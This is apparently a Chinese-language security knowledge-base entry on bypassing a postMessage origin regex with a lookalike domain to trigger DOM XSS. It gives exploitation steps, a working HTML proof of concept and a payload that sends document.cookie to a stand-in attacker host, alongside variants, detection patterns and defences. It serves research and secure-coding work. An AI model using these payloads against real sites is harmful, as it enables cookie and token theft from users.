---
id: web-generic-xss-postmessage-origin-regex-lookalike-domain-bypass
title: postMessage 接收端 Origin 正则未按域名标签边界匹配：注册形似域名（如 aaaevoa.me 命中 /^http:\/\/.*evoa\.me$/）绕过 e.origin 校验，经 innerHTML 触发 DOM XSS 窃取 Cookie
type: scenario
domain: web
path: web/generic/xss
technique: postmessage-origin-regex-lookalike-domain-bypass
tags:
- web
- xss
- dom-xss
- postmessage
- iframe
- origin-validation
- regex-bypass
- lookalike-domain
- cookie-theft
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1344
  verified_at: '2026-12-17T04:52:22+08:00'
  notes: 已对照原文全文与14张截图核对：图 08 evil.com/evil.php 无校验基线与图 09 aaaevoa.me/evil.php 绕过（正则 /^http:\/\/.*evoa\.me$/，payload <img src=# onerror=alert(document.cookie)>，弹出来自 http://aaa.evoa.me 的页面说 flag=flag%7Bthis_is_flag%7D）均与原文一致；innerHTML sink、postMessage 跨源可调用方法/属性清单一致。已修正一处表述：跨源可访问属性中 location 可写、其余只读。未在浏览器复现。
url: /docs/web/generic/xss/web-generic-xss-postmessage-origin-regex-lookalike-domain-bypass/
draft: false
kb_aliases:
- postMessage origin 正则绕过
- e.origin 正则校验不严
- 形似域名绕过 postMessage 白名单
- aaaevoa.me 绕过
- postMessage innerHTML DOM XSS
- postMessage Cookie 窃取
---

## 一句话结论

当页面的 `message` 事件监听器用不严谨的正则校验 `e.origin`（如 `/^http:\/\/.*evoa\.me$/`，域名前没有标签边界 `\.`/`(^|\.)`，`.*` 可以吞掉额外字符）并把 `e.data` 写入 `innerHTML` 时，攻击者只需注册一个字符串能命中该正则的形似域名（如 `aaaevoa.me`，其 Origin `http://aaaevoa.me` 被 `.*evoa\.me$` 匹配），在自己的页面里用 iframe 嵌入目标页并 `postMessage` 一个 `<img src=# onerror=...>` 载荷，即可在目标域执行任意 JS、读取 `document.cookie` 等数据。

## 原理

- **e.origin 的格式**：message 事件里的 `e.origin` 是被发送窗口的源，格式为 `scheme://host[:port]`（无路径、默认端口省略），例如 `http://aaa.evoa.me`。
- **正则为什么不严**：示例代码 `/^http:\/\/.*evoa\.me$/.test(e.origin)` 只要求源以 `http://` 开头、以 `evoa.me` 结尾；`.*` 可匹配任意前缀字符，且 `evoa\.me` 前没有要求一个点号作为域名标签边界。于是 `http://aaaevoa.me`（注册域名 `aaaevoa.me`，字符串末尾正是 `evoa.me`）也满足匹配——`.*` 吃掉开头的 `aaa` 即可。
- **校验之后的 sink**：监听器把 `e.data` 赋给 `document.getElementById('name').innerHTML`，HTML 字符串被解析，`<img src=# onerror=alert(document.cookie)>` 的 `onerror` 在目标页面的源上下文执行，于是能读到目标域 `document.cookie`（原文 demo 读到 `flag=flag%7Bthis_is_flag%7D` 一类内容）、DOM、CSRF Token。
- **为什么能从外部页面触发**：`window.postMessage(data, targetOrigin)` 是浏览器允许跨源调用的少数 window 方法之一（跨源可调用的还有 `blur/close/focus`，以及可访问的 `closed/frames/length/location/opener/parent/self/top/window` 等属性（location 可写、其余只读），见原文所列 MDN 表格）。攻击者页面 `evil.php` 用 `<iframe src="//evoa.me/1.php">` 嵌入目标页面，加载后执行 `iframe.contentWindow.postMessage(payload, "*")`，消息成功送进目标窗口；拦截点只剩接收端的 `e.origin` 校验。
- **对比无校验基线**：如果监听器完全不判断 `e.origin`（原文前一个例子 `evil.com/evil.php` 直接发送同一 payload），同样可以 XSS；本卡针对的是“有校验但不严”的场景，此时关键在分析正则能匹配哪些攻击者可注册的域名。
- **危害**：目标域下 DOM XSS（可读取非 HttpOnly Cookie、本地/会话存储、页面内 token、伪造请求）；若 Cookie 为域 Cookie 或配合子域 cookie tossing，还能扩大影响。

## 触发条件

- 目标页面注册了 `window.addEventListener('message', ...)`，且 `e.data` 进入 `innerHTML`/`outerHTML`/`document.write`/`eval` 等 HTML/JS sink；
- 监听器校验 `e.origin`，但正则存在缺陷：域名前无标签边界（如 `.*evoa\.me$`）、未以 `$` 结尾、点号未转义、或只做 `startsWith`/`contains`/`indexOf` 包含匹配；
- 存在一个攻击者可注册、其 Origin 字符串能命中该正则的域名（如给 `.*evoa\.me$` 加前缀得到 `aaaevoa.me`；未锚定 `$` 时可在后面追加 `.evil.com`）；
- 目标页可被 iframe 嵌入（无 `X-Frame-Options: DENY/SAMEORIGIN`、无 CSP `frame-ancestors` 限制），或能以 `window.open` 打开并持有窗口引用；
- 目标源为 `http://`（若正则只匹配 `http://`，攻击者需以 http 服务该形似域名）。

## 利用步骤

1. 审计页面 JS：搜索 `addEventListener('message'` / `onmessage`，记录 `e.origin` 校验逻辑与 `e.data` 的去向（sink）。
2. 分析 `e.origin` 校验：若是正则，确认锚点、点号转义与域名标签边界；找出一个攻击者可注册、能匹配该正则的域名（如正则 `^http://.*evoa\.me$` → 注册 `aaaevoa.me`；正则不以 `$` 结尾 → 尝试 `evoa.me.<attacker>`）。
3. 注册该形似域名并托管攻击页面；确认目标页可被嵌入 iframe。
4. 攻击页中嵌入目标页 `<iframe id="f" src="//target">`，在 `load` 后调用 `f.contentWindow.postMessage(payload, '*')`，payload 例如 `<img src=# onerror=alert(document.cookie)>` 或外带型 `<img src=x onerror="location='//attacker/?c='+encodeURIComponent(document.cookie)">`。
5. 确认弹窗/外带请求：若成功，说明 `e.origin` 校验被绕过；利用该 XSS 读取 Cookie/token 或发起伪请求。
6. 测试完成通知厂商，停止进一步利用。

## PoC

```html
<!-- 目标页（原文 demo）：注册 message 监听，正则未要求域名标签边界 -->
<?php setcookie("flag", "flag{this_is_flag}"); ?>
<iframe id='iframe' src="//bbb.evoa.me/2.php"></iframe>
<h1 id="name"></h1>
<script>
window.addEventListener('message', function (e) {
    if (/^http:\/\/.*evoa\.me$/.test(e.origin))
        document.getElementById('name').innerHTML = e.data;
});
</script>
```

```html
<!-- 攻击者页面：注册形似域名 aaaevoa.me，Origin http://aaaevoa.me 命中上述正则 -->
<iframe id="iframe" src="//evoa.me/1.php"></iframe>
<script>
document.getElementById('iframe').onload = function () {
    // 原文字面 payload 为 "<img src=# onerror=alert(document.cookie)>"
    this.contentWindow.postMessage("<img src=# onerror=alert(document.cookie)>", "*");
};
</script>
```

```text
原文实测结果：
- 校验正则为 /^http:\/\/.*evoa\.me$/，测试宿主为 http://aaa.evoa.me/1.php；
- 攻击域 aaaevoa.me/evil.php 发送 postMessage 后弹出目标域 Cookie：
  flag=flag%7Bthis_is_flag%7D
- 若监听器无任何 origin 校验（evil.com 直接发送），同样可触发（基线变体）。
```

## 变体与关联

- 关联（同 sink 基线）：[[web-generic-xss-data-iframe-postmessage-innerhtml]]（接收端完全不校验来源 + `e.data` 写入 innerHTML；本卡是其“有正则校验但可绕过”的 bypass 变体，差别在需要找一个匹配正则的形似域名）。
- 关联（同类白名单宽松匹配）：[[web-generic-cors-wildcard-subdomain-predomain-credentials-read]]（CORS 用 contains/前缀匹配白名单，注册 `victim.com.attacker.com` 绕过）、[[web-generic-cors-reflect-origin-credentials-read]]。
- 关联（postMessage 发送端域校验绕过）：[[web-generic-url-backslash-authority-whitelist-bypass-postmessage-leak]]（那是对 targetOrigin/发送目标的 URL 解析差异，不是接收端 `e.origin` 正则）。
- 关联（其他 postMessage sink）：[[web-generic-xss-postmessage-object-assign-window-global-injection]]（`Object.assign(window, e.data)`）、[[web-generic-browser-extension-postmessage-forged-message]]、[[web-generic-browser-extension-postmessage-bridge-xhr-sop-bypass]]。
- 变体：正则不以 `$` 结尾 → 用 `evoa.me.attacker.com` 后缀；点号未转义（`evoa.me`）→ `evoaXme`；只判断 `startsWith('http://evoa.me')` → 可用 `http://evoa.me.evil.com` 或 userinfo `http://evoa.me@evil.com`；`.*` 匹配任意字符 → 任意前缀域名 `xevoa.me`。
- 变体：若监听器只检查 `e.origin === 'null'`，`data:`/沙箱 iframe 的 `null` 源可直接满足（见 data-iframe 卡）。
- 边界：接收端若用精确字符串比较 `e.origin === 'https://trusted.example'`、并校验 `e.source`，或 sink 使用 `textContent`，则无法利用；目标页有 `X-Frame-Options`/`frame-ancestors` 且无法 window.open 时不可达。

## 检测与防御

- 防御（接收端）：`e.origin` 用精确白名单比较（`ALLOWED.includes(e.origin)`）或 `new URL(e.origin)` 解析后对 `protocol + hostname(+port)` 精确比对；如需允许子域，按标签边界判断（`hostname === 'evoa.me' || hostname.endsWith('.evoa.me')`），禁止 `.*`/`contains`/未锚定正则。
- 防御（接收端）：同时校验 `e.source` 是否为预期窗口；`e.data` 仅通过 `textContent`/属性赋值使用，禁止 `innerHTML`、`document.write`、`eval`；对消息做结构化白名单（只接受 JSON 的固定字段）。
- 防御（页面）：设置 `X-Frame-Options: DENY/SAMEORIGIN` 或 CSP `frame-ancestors 'none'/'self'`，减少被嵌入面；敏感 Cookie 加 `HttpOnly`、`SameSite`。
- 检测：代码审计/SAST 搜索 `addEventListener('message'` 及 `/\^http.*\.test\(e\.origin\)/`、`indexOf(e.origin)`、`includes(e.origin)` 等模式；域名监控关注与主域形似的注册（如 `aaaevoa.me` 类前后缀拼接域名）及来源为可疑 Reference/Origin 的请求；对页面内 `innerHTML` 赋值行为做 CSP 报告。
